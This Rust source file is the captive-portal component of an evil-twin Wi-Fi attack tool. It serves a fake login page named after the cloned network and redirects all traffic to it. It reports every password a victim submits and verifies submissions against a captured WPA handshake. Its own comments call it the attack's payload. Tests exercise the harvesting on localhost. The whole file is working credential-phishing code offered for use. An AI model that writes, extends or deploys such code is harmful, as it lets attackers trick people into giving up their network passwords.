//! Captive portal HTTP server.
//!
//! Serves a login page in the shape of the twin's SSID, accepts password
//! submissions, and reports every attempt as a [`PortalEvent`]. Whether a
//! submitted password is *correct* is delegated to an injected [`Verifier`]:
//!
//! - [`AcceptAll`] implements `AcceptEverything` mode (every password works).
//! - [`Hardcoded`] compares against a known password.
//! - [`HandshakeVerifier`] implements `VerifyHandshake` mode: it checks a
//!   submitted password against a captured WPA handshake.
//!
//! The server is intentionally thin and testable headless: bind a listener,
//! serve, and drive it over plain HTTP.

use std::collections::HashMap;
use std::sync::Arc;

use axum::Router;
use axum::extract::Form;
use axum::extract::State;
use axum::response::Html;
use axum::routing::{get, post};
use tokio::net::TcpListener;
use tokio::sync::mpsc;

use crate::core::wpa::WpaHandshake;

/// How submitted passwords are judged.
pub trait Verifier: Send + Sync {
    /// Whether `password` is the real network password.
    fn verify(&self, password: &str) -> bool;
}

/// A verifier that accepts every password (`AcceptEverything` mode).
pub struct AcceptAll;

impl Verifier for AcceptAll {
    fn verify(&self, _password: &str) -> bool {
        true
    }
}

/// A verifier that compares against a known password (`Hardcoded` mode).
pub struct Hardcoded {
    password: String,
}

impl Hardcoded {
    /// Compare against the given known password.
    pub fn new(password: String) -> Self {
        Self { password }
    }
}

impl Verifier for Hardcoded {
    fn verify(&self, password: &str) -> bool {
        password == self.password
    }
}

/// A verifier that checks a password against a captured WPA handshake
/// (`VerifyHandshake` mode).
///
/// This is the payload of the evil twin: a victim enters the real network
/// password, and this verifier proves it against the 4-way handshake captured
/// from the genuine AP before the portal ever opens.
pub struct HandshakeVerifier {
    handshake: WpaHandshake,
}

impl HandshakeVerifier {
    /// Verify passwords against the given captured handshake.
    pub fn new(handshake: WpaHandshake) -> Self {
        Self { handshake }
    }
}

impl Verifier for HandshakeVerifier {
    fn verify(&self, password: &str) -> bool {
        self.handshake.verify(password)
    }
}

/// An event the portal reports to the engine.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PortalEvent {
    /// A client submitted a password (valid or not).
    Credential {
        /// The twin SSID the victim connected to.
        ssid: String,
        /// The submitted password.
        password: String,
    },
    /// The submitted password passed verification.
    Success {
        /// The twin SSID.
        ssid: String,
        /// The correct password.
        password: String,
    },
}

/// Errors from running the portal server.
#[derive(Debug, thiserror::Error)]
pub enum PortalError {
    /// The listener could not be bound.
    #[error("failed to bind portal listener on {addr}: {source}")]
    Bind {
        /// The address that failed to bind.
        addr: String,
        /// The underlying I/O error.
        source: std::io::Error,
    },
    /// Serving failed after binding.
    #[error(transparent)]
    Io(#[from] std::io::Error),
}

/// Shared portal state handed to every handler.
struct PortalShared {
    ssid: String,
    verifier: Arc<dyn Verifier>,
    events: mpsc::Sender<PortalEvent>,
}

/// The captive portal.
///
/// Construct one, then [`serve`](Portal::serve) it on a bound listener. It is
/// cheap to build and owns nothing that outlives the serve task.
pub struct Portal {
    shared: Arc<PortalShared>,
}

impl Portal {
    /// Build a portal for the given SSID.
    ///
    /// `verifier` decides which passwords pass; pick it to match the portal
    /// mode. `events` receives every credential and success as a
    /// [`PortalEvent`].
    pub fn new(
        ssid: String,
        verifier: Box<dyn Verifier>,
        events: mpsc::Sender<PortalEvent>,
    ) -> Self {
        Self {
            shared: Arc::new(PortalShared {
                ssid,
                verifier: Arc::from(verifier),
                events,
            }),
        }
    }

    /// The router with the portal routes wired to this portal's state.
    fn router(&self) -> Router {
        Router::new()
            .route("/", get(login_page))
            .route("/submit", post(submit_password))
            // Real victims land on arbitrary URLs after iptables redirection;
            // every one of them gets the login page.
            .fallback(get(login_page))
            .with_state(self.shared.clone())
    }

    /// Serve the portal on an already-bound listener until the connection
    /// closes or an I/O error occurs.
    ///
    /// # Errors
    ///
    /// Returns the underlying I/O error if serving fails.
    pub async fn serve(self, listener: TcpListener) -> std::io::Result<()> {
        axum::serve(listener, self.router()).await
    }

    /// Build the portal, bind it, and serve on the port given in `addr`.
    ///
    /// # Errors
    ///
    /// Returns [`PortalError::Bind`] if the listener cannot be bound.
    pub async fn serve_on(self, addr: &str) -> Result<(), PortalError> {
        let listener = TcpListener::bind(addr)
            .await
            .map_err(|source| PortalError::Bind {
                addr: addr.to_string(),
                source,
            })?;
        self.serve(listener).await.map_err(Into::into)
    }
}

/// Render the login page, optionally with an error notice.
async fn login_page(State(shared): State<Arc<PortalShared>>) -> Html<String> {
    Html(shared.login_page(None))
}

/// Accept a password submission, report it, and judge it with the verifier.
async fn submit_password(
    State(shared): State<Arc<PortalShared>>,
    Form(form): Form<HashMap<String, String>>,
) -> Html<String> {
    let password = form.get("password").cloned().unwrap_or_default();
    let ssid = shared.ssid.clone();
    let _ = shared.events.try_send(PortalEvent::Credential {
        ssid: ssid.clone(),
        password: password.clone(),
    });

    if shared.verifier.verify(&password) {
        let _ = shared
            .events
            .try_send(PortalEvent::Success { ssid, password });
        Html(success_page())
    } else {
        Html(shared.login_page(Some("Wrong password. Please try again.")))
    }
}

impl PortalShared {
    fn login_page(&self, error: Option<&str>) -> String {
        let ssid = escape_html(&self.ssid);
        let error_html = error
            .map(|message| format!(r#"<p style="color:#c0392b">{}</p>"#, escape_html(message)))
            .unwrap_or_default();
        format!(
            "<!DOCTYPE html>\
             <html><head><meta charset=\"utf-8\"><title>{ssid}</title>\
             <meta name=\"viewport\" content=\"width=device-width,initial-scale=1\"></head>\
             <body style=\"font-family:sans-serif;text-align:center;margin-top:10vh\">\
             <h1>{ssid}</h1>\
             <p>Enter the network password to continue.</p>\
             {error_html}\
             <form method=\"post\" action=\"/submit\">\
             <input type=\"password\" name=\"password\" autofocus required>\
             <button type=\"submit\">Connect</button>\
             </form></body></html>"
        )
    }
}

/// The page shown after a correct password.
fn success_page() -> String {
    "<!DOCTYPE html>\
     <html><head><meta charset=\"utf-8\"><title>Connected</title></head>\
     <body style=\"font-family:sans-serif;text-align:center;margin-top:10vh\">\
     <h1>Connected</h1>\
     <p>You are now online.</p></body></html>"
        .to_string()
}

/// Escape HTML metacharacters in attacker-controlled strings.
fn escape_html(input: &str) -> String {
    input
        .replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
        .replace('"', "&quot;")
        .replace('\'', "&#39;")
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::time::Duration;

    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpStream;

    use crate::config::PortalMode;
    use crate::core::wpa::{MicCipher, WpaHandshake};

    fn verifier_for(mode: PortalMode) -> Box<dyn Verifier> {
        match mode {
            PortalMode::AcceptEverything => Box::new(AcceptAll),
            PortalMode::Hardcoded => Box::new(Hardcoded::new("SecurePass123".into())),
            PortalMode::VerifyHandshake => Box::new(AcceptAll),
        }
    }

    /// Start a portal on an ephemeral port, returning its address and the
    /// receiver of its events.
    async fn spawn_portal(mode: PortalMode) -> (String, mpsc::Receiver<PortalEvent>) {
        let (events_tx, events_rx) = mpsc::channel(16);
        let portal = Portal::new("HomeWiFi".into(), verifier_for(mode), events_tx);
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        tokio::spawn(async move {
            if let Err(err) = portal.serve(listener).await {
                eprintln!("PORTAL SERVE ERROR: {err}");
            }
        });
        (addr.to_string(), events_rx)
    }

    /// Raw HTTP exchange over a TCP socket, returning the response body.
    ///
    /// Does not half-close the socket after writing (that can race the
    /// response); the request carries `Connection: close` so the server closes
    /// it for us, and we read until EOF.
    async fn http(addr: &str, request: &str) -> String {
        let mut stream = TcpStream::connect(addr).await.unwrap();
        stream.write_all(request.as_bytes()).await.unwrap();

        let mut response = String::new();
        let mut buf = [0u8; 2048];
        loop {
            match tokio::time::timeout(Duration::from_secs(2), stream.read(&mut buf)).await {
                Ok(Ok(0)) => break,
                Ok(Ok(n)) => response.push_str(&String::from_utf8_lossy(&buf[..n])),
                Ok(Err(err)) => panic!("portal read error: {err}"),
                Err(_) => panic!("portal read timed out"),
            }
        }
        response
    }

    fn body(response: &str) -> &str {
        response.split("\r\n\r\n").nth(1).unwrap_or_default()
    }

    #[tokio::test]
    async fn login_page_served_on_root() {
        let (addr, _events) = spawn_portal(PortalMode::AcceptEverything).await;
        let response = http(
            &addr,
            "GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n",
        )
        .await;
        assert!(response.contains("200 OK"), "got: {response:?}");
        assert!(body(&response).contains("HomeWiFi"));
        assert!(body(&response).contains("name=\"password\""));
    }

    #[tokio::test]
    async fn unknown_paths_serve_login_page() {
        let (addr, _events) = spawn_portal(PortalMode::AcceptEverything).await;
        let response = http(
            &addr,
            "GET /something HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n",
        )
        .await;
        assert!(body(&response).contains("name=\"password\""));
    }

    #[tokio::test]
    async fn accept_everything_harvests_and_succeeds() {
        let (addr, mut events) = spawn_portal(PortalMode::AcceptEverything).await;
        let payload = "password=hunter2";
        let response = http(
            &addr,
            &format!(
                "POST /submit HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                payload.len(),
                payload
            ),
        )
        .await;
        assert!(body(&response).contains("Connected"));

        let credential = events.recv().await.unwrap();
        assert_eq!(
            credential,
            PortalEvent::Credential {
                ssid: "HomeWiFi".into(),
                password: "hunter2".into(),
            }
        );
        assert_eq!(
            events.recv().await.unwrap(),
            PortalEvent::Success {
                ssid: "HomeWiFi".into(),
                password: "hunter2".into(),
            }
        );
    }

    #[tokio::test]
    async fn hardcoded_mode_rejects_wrong_password() {
        let (addr, mut events) = spawn_portal(PortalMode::Hardcoded).await;
        let payload = "password=nope";
        let response = http(
            &addr,
            &format!(
                "POST /submit HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                payload.len(),
                payload
            ),
        )
        .await;
        assert!(body(&response).contains("Wrong password"));

        assert_eq!(
            events.recv().await.unwrap(),
            PortalEvent::Credential {
                ssid: "HomeWiFi".into(),
                password: "nope".into(),
            }
        );
        // No success event for a wrong password.
        assert!(events.try_recv().is_err());
    }

    #[tokio::test]
    async fn hardcoded_mode_accepts_correct_password() {
        let (addr, mut events) = spawn_portal(PortalMode::Hardcoded).await;
        let payload = "password=SecurePass123";
        let response = http(
            &addr,
            &format!(
                "POST /submit HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                payload.len(),
                payload
            ),
        )
        .await;
        assert!(body(&response).contains("Connected"));
        assert_eq!(
            events.recv().await.unwrap(),
            PortalEvent::Credential {
                ssid: "HomeWiFi".into(),
                password: "SecurePass123".into(),
            }
        );
        assert_eq!(
            events.recv().await.unwrap(),
            PortalEvent::Success {
                ssid: "HomeWiFi".into(),
                password: "SecurePass123".into(),
            }
        );
    }

    #[test]
    fn html_is_escaped() {
        assert_eq!(
            escape_html("<script>&\"'"),
            "&lt;script&gt;&amp;&quot;&#39;"
        );
    }

    /// Build a synthetic CCMP handshake whose real password is known, using
    /// the same helper the wpa module's own tests use.
    fn synthetic_handshake() -> WpaHandshake {
        let ssid = "HomeWiFi".to_string();
        let ap: crate::model::MacAddress = "A2:DB:22:AF:08:A0".parse().unwrap();
        let client: crate::model::MacAddress = "AA:BB:CC:DD:EE:FF".parse().unwrap();
        let anonce = [0x11u8; 32];
        let snonce = [0x22u8; 32];
        let frame = vec![0x01, 0x03, 0x00, 0x75, 0xfe, 0x00, 0x0a, 0x00, 0x00];
        let provisional = WpaHandshake::new(
            ssid.clone(),
            ap,
            client,
            anonce,
            snonce,
            frame.clone(),
            [0u8; 16],
            MicCipher::Ccmp,
        );
        let mic = provisional.candidate_mic("S3cret-Pass!");
        WpaHandshake::new(
            ssid,
            ap,
            client,
            anonce,
            snonce,
            frame,
            mic,
            MicCipher::Ccmp,
        )
    }

    #[tokio::test]
    async fn verify_handshake_mode_accepts_real_password_only() {
        let handshake = synthetic_handshake();
        let (events_tx, mut events) = mpsc::channel(16);
        let portal = Portal::new(
            "HomeWiFi".into(),
            Box::new(HandshakeVerifier::new(handshake)),
            events_tx,
        );
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap().to_string();
        tokio::spawn(async move {
            let _ = portal.serve(listener).await;
        });

        let wrong = "not-the-password";
        let response = http(
            &addr,
            &format!(
                "POST /submit HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {}\r\nConnection: close\r\n\r\npassword={}",
                wrong.len() + "password=".len(),
                wrong
            ),
        )
        .await;
        assert!(body(&response).contains("Wrong password"));

        let correct = "S3cret-Pass!";
        let response = http(
            &addr,
            &format!(
                "POST /submit HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {}\r\nConnection: close\r\n\r\npassword={}",
                correct.len() + "password=".len(),
                correct
            ),
        )
        .await;
        assert!(body(&response).contains("Connected"));

        assert_eq!(
            events.recv().await.unwrap(),
            PortalEvent::Credential {
                ssid: "HomeWiFi".into(),
                password: wrong.into(),
            }
        );
        // The correct attempt reports a credential then a success.
        assert_eq!(
            events.recv().await.unwrap(),
            PortalEvent::Credential {
                ssid: "HomeWiFi".into(),
                password: correct.into(),
            }
        );
        assert_eq!(
            events.recv().await.unwrap(),
            PortalEvent::Success {
                ssid: "HomeWiFi".into(),
                password: correct.into(),
            }
        );
    }
}
